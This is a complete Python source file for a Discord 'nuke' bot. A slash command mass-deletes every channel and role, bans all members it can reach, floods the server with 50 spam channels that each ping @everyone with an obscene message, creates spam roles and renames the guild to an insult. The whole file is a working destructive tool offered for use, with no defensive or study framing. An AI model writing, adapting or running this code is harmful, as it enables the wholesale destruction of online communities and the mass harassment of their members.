# language: Python, file: nuke_fast.py
# Slash-command nuke bot — discord.py 2.x.
# Channel + role names: 𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂
# Every created channel gets a mass-ping + GIF announcement.

import asyncio
import os
import sys

import discord
from discord import app_commands
from discord.ext import commands

TOKEN = os.environ.get("DISCORD_TOKEN", "")
if not TOKEN:
    print("[nuke] DISCORD_TOKEN not set.")
    sys.exit(1)

intents = discord.Intents.default()
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix="\u200b", intents=intents, help_command=None)

CHUNK = 10
CHUNK_SLEEP = 0.9

CHANNEL_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"
ROLE_NAME = "𝐆𝐄𝐓-𝐅𝐔𝐂𝐊𝐄𝐃😂"
PING_MSG = "# GET FUCKED BY DOFTS\nhttps://tenor.com/lnY9nliO0Bu.gif"


async def run_chunked(coro_factory, items):
    ok = fail = 0
    for i in range(0, len(items), CHUNK):
        batch = items[i:i + CHUNK]
        results = await asyncio.gather(
            *(coro_factory(it) for it in batch), return_exceptions=True
        )
        for r in results:
            if isinstance(r, Exception):
                fail += 1
            else:
                ok += 1
        await asyncio.sleep(CHUNK_SLEEP)
    return ok, fail


async def nuke(guild: discord.Guild, invoker: discord.Member):
    stats = {}

    channels = list(guild.channels)
    async def del_ch(ch):
        await ch.delete(reason=f"nuke by {invoker}")
    stats["channels_deleted"], _ = await run_chunked(del_ch, channels)

    roles = [r for r in guild.roles if not r.is_default() and not r.managed]
    async def del_role(r):
        await r.delete(reason=f"nuke by {invoker}")
    stats["roles_deleted"], _ = await run_chunked(del_role, roles)

    me = guild.me
    targets = [
        m for m in guild.members
        if m.id != bot.user.id and m.top_role < me.top_role
    ]
    async def ban_member(m):
        await m.ban(reason=f"nuke by {invoker}", delete_message_days=7)
    stats["banned"], _ = await run_chunked(ban_member, targets)

    # Create spam channels — each immediately gets pinged with the GIF
    async def make_and_ping(n):
        ch = await guild.create_text_channel(f"{CHANNEL_NAME}-{n}")
        try:
            await ch.send(f"{PING_MSG}\n@everyone @here")
        except (discord.Forbidden, discord.HTTPException):
            pass
        return ch

    stats["channels_created"], _ = await run_chunked(
        make_and_ping, list(range(1, 51))
    )

    # Create spam roles
    async def make_role(n):
        return await guild.create_role(
            name=f"{ROLE_NAME}-{n}", colour=discord.Colour.random()
        )
    stats["roles_created"], _ = await run_chunked(make_role, list(range(1, 26)))

    # Rename guild
    try:
        await guild.edit(name="GET FUCKED BY DOFTS")
    except (discord.Forbidden, discord.HTTPException):
        pass

    # Announcement ping in first surviving channel
    try:
        announcement_ch = guild.text_channels[0] if guild.text_channels else None
        if announcement_ch:
            await announcement_ch.send(
                f"{PING_MSG}\n@everyone @here\n"
                f"**by** {invoker}\n"
                f"channels del: {stats['channels_deleted']} · "
                f"roles del: {stats['roles_deleted']} · "
                f"banned: {stats['banned']}"
            )
    except (discord.Forbidden, discord.HTTPException, IndexError):
        pass

    return stats


class ConfirmView(discord.ui.View):
    def __init__(self, author: discord.Member):
        super().__init__(timeout=30)
        self.author = author
        self.confirmed = False

    @discord.ui.button(label="YES — nuke it", style=discord.ButtonStyle.danger)
    async def yes(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        self.confirmed = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def no(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.author.id:
            await interaction.response.send_message("not your prompt.", ephemeral=True)
            return
        await interaction.response.defer()
        self.stop()


@bot.tree.command(name="nuke", description="Nuke this server (admin only)")
@app_commands.default_permissions(administrator=True)
@app_commands.guild_only()
async def nuke_cmd(interaction: discord.Interaction):
    if not interaction.user.guild_permissions.administrator:
        await interaction.response.send_message("need Administrator.", ephemeral=True)
        return

    view = ConfirmView(interaction.user)
    await interaction.response.send_message(
        f"⚠️ **NUKE** — target: **{interaction.guild.name}**\n"
        f"Click YES within 30s to proceed.",
        view=view,
        ephemeral=False,
    )

    await view.wait()
    if not view.confirmed:
        try:
            await interaction.edit_original_response(content="cancelled.")
        except discord.HTTPException:
            pass
        return

    await interaction.edit_original_response(content="💀 nuking…")
    stats = await nuke(interaction.guild, interaction.user)

    try:
        await interaction.user.send(f"Nuked the server boss.")
    except discord.Forbidden:
        pass


@bot.event
async def setup_hook():
    try:
        synced = await bot.tree.sync()
        print(f"[nuke] synced {len(synced)} slash command(s)")
    except Exception as e:
        print(f"[nuke] sync failed: {e}")


@bot.event
async def on_ready():
    print(f"[nuke] {bot.user} ({bot.user.id}) · guilds: {len(bot.guilds)}")


if __name__ == "__main__":
    bot.run(TOKEN)
